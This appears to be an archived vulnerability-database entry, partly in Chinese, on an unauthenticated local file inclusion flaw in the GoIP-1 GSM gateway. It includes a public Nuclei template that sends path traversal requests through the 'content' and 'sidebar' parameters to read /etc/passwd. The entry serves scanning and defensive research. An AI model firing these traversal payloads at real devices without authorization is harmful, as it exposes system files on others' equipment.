---
title: 'goip-1-lfi: GoIP-1 GSM - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: GoIP-1 GSM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/goip-1-lfi.yaml
biupoc_url: https://poc.biu.life/ti/AinNAZ2i3gsaUv2fqfrCSkzAV1h_dyBiwSTN9Y7OIkt9rGdXX2hXAFXB0oDag95y_Ow4G4T_yoTZIwBcjMVHUYBNOn5Q
references:
- https://s4e.io/tools/goip-1-gsm-local-file-inclusion
- https://www.exploit-db.com/exploits/50775
- https://nvd.nist.gov/vuln/detail/CVE-2022-4982
- https://github.com/advisories/GHSA-vg8c-fh8r-h6j2
- https://shufflingbytes.com/posts/hacking-goip-gsm-gateway/
- https://www.vulncheck.com/advisories/dbltek-goip-unauthenticated-lfi
- https://cxsecurity.com/issue/WLB-2022070065
- https://www.exploit-db.com/exploits/44051
---

# goip-1-lfi: GoIP-1 GSM - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AinNAZ2i3gsaUv2fqfrCSkzAV1h_dyBiwSTN9Y7OIkt9rGdXX2hXAFXB0oDag95y_Ow4G4T_yoTZIwBcjMVHUYBNOn5Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：GoIP-1 GSM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

GoIP-1 GSM is vulnerable to local file inclusion because input passed thru the 'content' or 'sidebar' GET parameter in 'frame.html' or 'frame.A100.html' is not properly sanitized before being used to read files. This can be exploited by an unauthenticated attacker to read arbitrary files on the affected system.

## PoC

```yaml
id: goip-1-lfi

info:
  name: GoIP-1 GSM - Local File Inclusion
  author: gy741
  severity: high
  description: GoIP-1 GSM is vulnerable to local file inclusion because input passed thru the 'content' or 'sidebar' GET parameter in 'frame.html' or 'frame.A100.html' is not properly sanitized before being used to read files. This can be exploited by an unauthenticated attacker to read arbitrary files on the affected system.
  reference:
    - https://shufflingbytes.com/posts/hacking-goip-gsm-gateway/
    - http://www.hybertone.com/uploadfile/download/20140304125509964.pdf
    - http://en.dbltek.com/latestfirmwares.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 2
  tags: gsm,goip,lfi,iot,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/default/en_US/frame.html?content=..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd"
      - "{{BaseURL}}/default/en_US/frame.A100.html?sidebar=..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd"

    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
# digest: 4a0a00473045022100bcb3775113faf5fbca03b7a2cd73779300c1d2030703fc5670ab6dae9e8613ed02205d804cae253ab774584ebebe9c2626323f4e4e31811b08086bd3556cf855b058:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_goip-1-lfi-goip-1-gsm-local-file-inclusion.yaml`](../../pocs/2025/2025_goip-1-lfi-goip-1-gsm-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/goip-1-lfi.yaml
- https://s4e.io/tools/goip-1-gsm-local-file-inclusion
- https://www.exploit-db.com/exploits/50775
- https://nvd.nist.gov/vuln/detail/CVE-2022-4982
- https://github.com/advisories/GHSA-vg8c-fh8r-h6j2
- https://shufflingbytes.com/posts/hacking-goip-gsm-gateway/
- https://www.vulncheck.com/advisories/dbltek-goip-unauthenticated-lfi
- https://cxsecurity.com/issue/WLB-2022070065
- https://www.exploit-db.com/exploits/44051
